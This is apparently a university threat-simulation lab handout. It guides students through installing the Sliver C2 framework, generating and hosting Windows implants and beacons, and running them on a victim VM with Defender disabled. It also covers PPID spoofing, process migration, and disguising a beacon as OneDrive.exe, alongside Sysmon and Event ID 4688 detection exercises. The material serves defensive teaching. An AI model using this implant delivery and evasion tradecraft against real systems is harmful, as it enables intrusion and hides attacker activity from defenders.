# "Hold the door!" Sliver is Coming!

**FORSEC-440 — Threat Simulation and Hunting (FA26)**
Division of Information Technology & Sciences — Digital Forensics & Cybersecurity Programs

In this lab, we configure our environment to test a C2 (Command and Control) framework. The lab contains several tasks that help you understand C2 frameworks and how their capabilities can be used when conducting red teaming or breach and attack simulation. The goal is to understand the Tactics, Techniques, and Procedures (TTPs) used by threat actors so we can build better detection capabilities.

## Objectives

In today's hands-on labs, you will perform the following:

- Task 1 — Working with Sliver
- Task 2 — Creating and Using Implants
- Task 3 — Interacting with Our Sessions
- Task 4 — PPID Spoofing
- Task 5 — Enable Command Line Auditing
- Task 6 — Process Injection
- Task 7 — Lessons Learned (Reflection)

## Outcomes

At the end of these tasks, you should be able to:

- Deploy a Sliver C2 framework
- Perform different Process Injection, PPID Spoofing, Migration, etc.
- Understand and update the Sysmon configuration to whitelist and monitor events
- Perform network investigations using Zeek logs

## Requirements

- An up and running Ubuntu Linux and Kali Linux system
- Virtual Machines:
  - GOAD Windows VMs
  - Kali Linux = `10.2.10.181` (double-check — your machines may have different IPs)
  - Ubuntu Server = `10.2.10.207`
- [Sliver C2](https://github.com/BishopFox/sliver/)
- [SysInternals](https://docs.microsoft.com/en-us/sysinternals/) / [System Informer](https://processhacker.sourceforge.io/)
- [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)

---

## Task #1 — Working with Sliver

Let's first start by installing Sliver C2 on our Kali Linux system. This can be done using the `apt` package manager.

```bash
sudo apt install sliver
```

On your Kali system, open a terminal and prepare at least two tabs. One tab will access the Sliver server, and another the Sliver client.

### 1.1. Starting Sliver

In one of your open tabs, run:

```bash
sliver-server
```

This should run the Sliver C2 server and welcome you with a message (*Figure 1.1 — Sliver Server Welcome Message*).

Before the first operator connects to the server, enable multiplayer mode:

```
[server] multiplayer
```

*Figure 1.2 — Sliver Multiplayer Mode Activated*

Run the `jobs` command to confirm the server is ready and operators can connect.

> **Deliverable #1.1** — What is the protocol and port number that the server is running on?

### 1.2. New Client

In another tab, running the Sliver client should not yet be able to connect to the server. Define a new operator at the server:

```
[server] sliver > new-operator -n forsec -l 10.2.10.181
```

> **Note:** Change the IP address to your Kali machine's IP address.

*Figure 1.3 — New Sliver Client (IPs reflect old lab network)*

Now, in another tab, import the Sliver client configuration (*Figure 1.4 — Importing Sliver Client Config*).

Run the Sliver client — it should connect to the team server and show a welcome message (*Figure 1.5 — Sliver Client Connecting to Team Server*).

Before moving further, confirm there are no open sessions ("trust, but verify"):

```
sliver > sessions
```

*Figure 1.6 — No Sessions Found*

At this point, you should be all set and ready for the fun part 🙂

---

## Task #2 — Creating and Using Implants

In this task we will create profiles and two different types of implants: sessions and beacons. Since we'll generate different types of implants, it's easier to create profiles first and then use those profiles as a base to build implants.

### 2.1. Creating Session Implant

Create the profile you need:

```
sliver > profiles new --mtls 10.2.10.181 --format exe --os windows --arch amd64 windows-session
```

> **Note:** Change the IP address to your Kali machine's IP address.

**Breakdown of the options:**

| Option | Meaning |
|---|---|
| `new` | Tell Sliver we want to create a new profile |
| `--mtls` | The type of communication channel to be used |
| `--format` | The type of implant |
| `--os` | The targeted operating system |
| `--arch` | The architecture used by our targeted system |
| `windows-session` | The name of the new profile (can be anything) |

Create the beacon profile:

```
sliver > profiles new beacon --mtls 10.2.10.181 --format exe --seconds 5 --jitter 3 --os windows --arch amd64 windows-beacon
```

*Figure 1.2 — Sliver C2 Beacon Profile*

**Breakdown of the new options:**

| Option | Meaning |
|---|---|
| `--seconds` | Duration to connect back to the C2 |
| `--jitter` | Randomize the callback to home |
| `windows-beacon` | The name used for this profile (can be anything) |

> **Deliverable 2.1** — Submit a screenshot showing the successful creation of the two profiles above (similar to *Figure 2.1*).

*Figure 2.2 — Sliver C2 Profiles Available (screenshot reflects old lab IP addr)*

### 2.2. Generating Implants & Starting a Web Server

Generate a session and beacon implant:

```
sliver > profiles generate --save ~/Public/implant.exe windows-session
```
*Figure 2.3 — Generating a Session Implant*

```
sliver > profiles generate --save ~/Public/beacon1.exe windows-beacon
```
*Figure 2.4 — Generating a Beacon Implant*

Before hosting them, navigate to the `~/Public` directory and check the implant type with the `file` command:

```bash
file implant.exe beacon.exe
```
*Figure 2.5 — Implants Generated*

> **Deliverable 2.2** — Submit a screenshot similar to *Figure 2.5* showing the type of implants you just created.

**Starting a Web Server using Python**

```bash
sudo python3 -m http.server 80
```
*Figure 2.6 — Using Python HTTP Server Module*

### 2.3. Preparing a Directory for Our Files

*Copying the Files to the Web Server Webroot*

For organizational purposes, create a `files` directory and copy the implants into it:

```bash
sudo mkdir /var/www/html/files
sudo cp ~/Public/*.exe /var/www/html/files
sudo chmod -R 755 /var/www/html/files/
```

Verify:

```bash
ls -lha /var/www/html/files/
```
*Figure 2.7 — File Directory with Sliver Generated Executables*

---

## Task #3 — Interacting with Our Sessions

In this task we will interact with our Sliver sessions. On the Sliver client, run the `sessions` command to see what sessions are available:

```
sessions
```

### 3.1. Activating mtls Listener

Before downloading and running the implants, activate the MTLS listener:

```
mtls
```
*Figure 3.1 — Activating mtls*

### 3.2. Downloading and Deploying Our Implants

With the listener active, go to the victim system, open a browser, and navigate to the IP address of the Kali Linux system (e.g. `http://10.2.10.181/files/`) to download the implants.

On the victim, right-click `implant.exe` and **Run as administrator**. If you see the "Windows protected your PC" message, click **More Info**, then **Run anyway**.

> **Note:** Make sure to disable Windows Defender.

The implant should start execution and connect back to the C2. On Kali, check the sessions again, then interact with a session:

```
sliver > use <session-id>
```

> *This command should be run on the Sliver client tab.*

> **Deliverable 3.1** — Submit proof that you have connected to the victim system (e.g. by running `ifconfig`, `whoami`, `ls`, etc.).

---

## Task #4 — PPID Spoofing

Suppose you want to spoof `explorer.exe` (a common parent process for user-initiated applications) as the parent of `mspaint.exe`.

### 4.1. Find the PID of explorer.exe

List processes with the `ps` command in Sliver:

```
ps
```

Look for `explorer.exe` and note its PID (e.g., 3832).

The syntax for the `execute` command in Sliver C2 to perform PPID spoofing is:

```
execute --ppid <PPID> "<path_to_executable>"
```

Example:

```
execute --ppid 436 "C:\Windows\System32\mspaint.exe"
```

This spawns `mspaint.exe` with its parent process ID (PPID) set to 436.

**How the command works**

- `--ppid 436` — specifies the Parent Process ID (PPID) to spoof; the new process (`mspaint.exe`) will appear as if spawned by the process with PID 436.
- `"C:\Windows\System32\mspaint.exe"` — the full path to the executable to spawn.

**Behavior:** Sliver creates a new process (`mspaint.exe`) and sets its parent process to the one with PID 436. This technique is often used to evade detection by making the new process appear legitimate.

**Alternative way — using Seatbelt**

On the Sliver server:

```
armory search seatbelt
armory install seatbelt
```

On the Sliver client:

```
Seatbelt –ppid 565 –process C:\Windows\system32\notepad.exe -- -group=system
```

Or via sideload:

```
sideload --ppid <ppid> --process <process> /tmp/test.exe
```

> For this example, make sure you have a test exe in the `/tmp` folder.

### 4.2. Verifying PPID Spoofing

To confirm PPID spoofing worked, use tools like Process Explorer or Sysinternals on the victim machine:

- **Open Process Explorer** on the victim machine.
- **Locate the new process** — find `mspaint.exe` in the process list (*Figure 4.1 — Process List*).
- **Check the parent process** — right-click `mspaint.exe` → **Properties**. Under the **Image** tab, check the **Parent** field; it should show PID 436 as the parent (*Figure 4.2 — MSPaint Properties*).

### 4.3. Detection with Sysmon

To detect PPID spoofing, configure Sysmon to log `ProcessCreate` events and monitor for anomalies in the `ParentProcessId` field.

> **Deliverable 4.1** — Submit proof showing that `mspaint.exe` has `explorer.exe` as the parent.

Detecting PPID spoofing with Sysmon can be tricky because Sysmon does not directly log the PPID in a straightforward way. Configure Sysmon to log `ProcessCreate` events and analyze the `ParentProcessId` field for anomalies. After updating the Sysmon configuration file, apply it with:

```
sysmon -c sysmon-config.xml
```

### 4.4. Analyze Sysmon Logs for PPID Spoofing

**What to look for**

- **Unexpected parent processes** — e.g. `mspaint.exe` spawned by `cmd.exe` instead of `explorer.exe` could indicate PPID spoofing.
- **Anomalies in parent-child relationships** — e.g. `explorer.exe` is a typical parent for `mspaint.exe`; if it's spawned by `svchost.exe`, that's suspicious.
- **Establish a baseline of normal behavior:**
  - `explorer.exe` often spawns user-initiated applications like `mspaint.exe`, `notepad.exe`, etc.
  - `svchost.exe` or `services.exe` typically spawns system services.
- **Identify anomalies:**
  - If `mspaint.exe` is spawned by `cmd.exe` or `powershell.exe`, it could indicate PPID spoofing.
  - If a system service is spawned by `explorer.exe`, it could be suspicious.

> **Deliverable 4.2** — Repeat the process and spoof `notepad.exe` to run out of `svchost.exe`. Make sure your Sysmon configuration is logging this, and provide proof that `notepad.exe` has `svchost.exe` as a parent.

**What will happen if you run the following command?**

```
cmd.exe /c "echo Hello, PPID Spoofing Test"
```

**Can you find the command line parameters in Sysmon?**

---

## Task #5 — Enable Command Line Auditing

Enable Command Line Process Auditing from the command line. This ensures that Event ID 4688 ("A new process has been created") logs full command-line details for processes.

### 5.1. Enable Process Command Line Auditing via AuditPol

Run as Administrator:

```
auditpol /set /subcategory:"Process Creation" /success:enable /failure:enable
```

This enables logging of Event ID 4688 (process creation events).

### 5.2. Enable Command Line Logging via Group Policy (Registry)

By default, Event ID 4688 does not capture the full command line. Modify the registry:

```
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit" /v ProcessCreationIncludeCmdLine_Enabled /t REG_DWORD /d 1 /f
```

This ensures command-line arguments are included in Event ID 4688 logs.

### 5.3. Verify the Configuration

Check that Process Creation Auditing is enabled:

```
auditpol /get /subcategory:"Process Creation"
```

Expected output:

```
Process Creation                    Success and Failure
```

Verify the command line logging registry setting:

```
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit" /v ProcessCreationIncludeCmdLine_Enabled
```

Expected output:

```
ProcessCreationIncludeCmdLine_Enabled    REG_DWORD    0x1
```

### 5.4. (Optional) Apply Group Policy Update

Force a Group Policy refresh to apply the change immediately:

```
gpupdate /force
```

### 5.5. Test Logging

Create a new process again:

```
cmd.exe /c "echo Hello, PPID Spoofing Test"
```

Check the Security Event Log for Event ID 4688 via PowerShell or Windows Event Viewer:

```powershell
Get-WinEvent -LogName Security | Where-Object { $_.Id -eq 4688 } | Select-Object -First 5
```

> **Deliverable 5.1** — Submit proof that you are now able to see command line parameters. You should see the full command-line arguments in the event details.

> **Deliverable 5.2** — Are you annoyed by the number of events `procexp64.exe` generates and logs in Sysmon? Exclude this program and show proof both of it being excluded and no longer appearing in Sysmon's results. Hint: "Event ID 10 (ProcessAccess)".

---

## Task #6 — Process Injection

In this task we will perform different process injection techniques.

### 6.1. Uploading the Beacon Implant

Before starting the process injection mechanism, upload `beacon.exe` to the target and rename it `OneDrive.exe`, from the existing Sliver session:

```
upload /home/vagrant/Public/beacon.exe "C:\Users\Public\OneDrive.exe"
```

Make sure the result is successful before moving forward.

**Q&A:** Why did we upload `beacon.exe` to the `C:\Users\Public` directory?

### 6.2. Migrate and Run

With the beacon ready, migrate to another process and then execute `OneDrive.exe` (beacon.exe) from there. Find a good parent process using `ps`:

```
ps -e Svchost
```

Use `migrate` to switch to that process:

```
migrate -p <pid>
```

> **Note:** You will need to change the session too.

> **Deliverable 6.1** — Submit proof that you have migrated to another process and are within the context of that process's session (Hint: use `getuid`, `getid`, etc.).

Launch `OneDrive.exe` from the new process you migrated to:

```
execute -O -o "C:\Users\Public\OneDrive.exe"
```

> **Deliverable 6.2** — Submit proof that `OneDrive.exe` is being launched from `svchost.exe` (the process you migrated to).

> **Deliverable 6.3** — Find a `svchost.exe` process running in session `-1` and try to migrate to it. Were you able to successfully migrate? Explain why.

> **Question:** Do you know what a session is or not?! Please ask your instructor.

---

## Task #7 — Lessons Learned (Reflection)

Please reflect and share what lessons you learned from this lab.

> **Deliverable #7.1** — Write a paragraph or two on what you learned in this lab. Include: what went well, what did not, and what could be improved.

---

## Resources

- [Sliver C2](https://github.com/BishopFox/sliver/)
- [SharPersist](https://github.com/mandiant/SharPersist)
- [Command Line Process Auditing](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/component-updates/command-line-process-auditing)
- [Fix Kali repo signatures](https://unix.stackexchange.com/questions/421821/invalid-signature-for-kali-linux-repositories-the-following-signatures-were-i)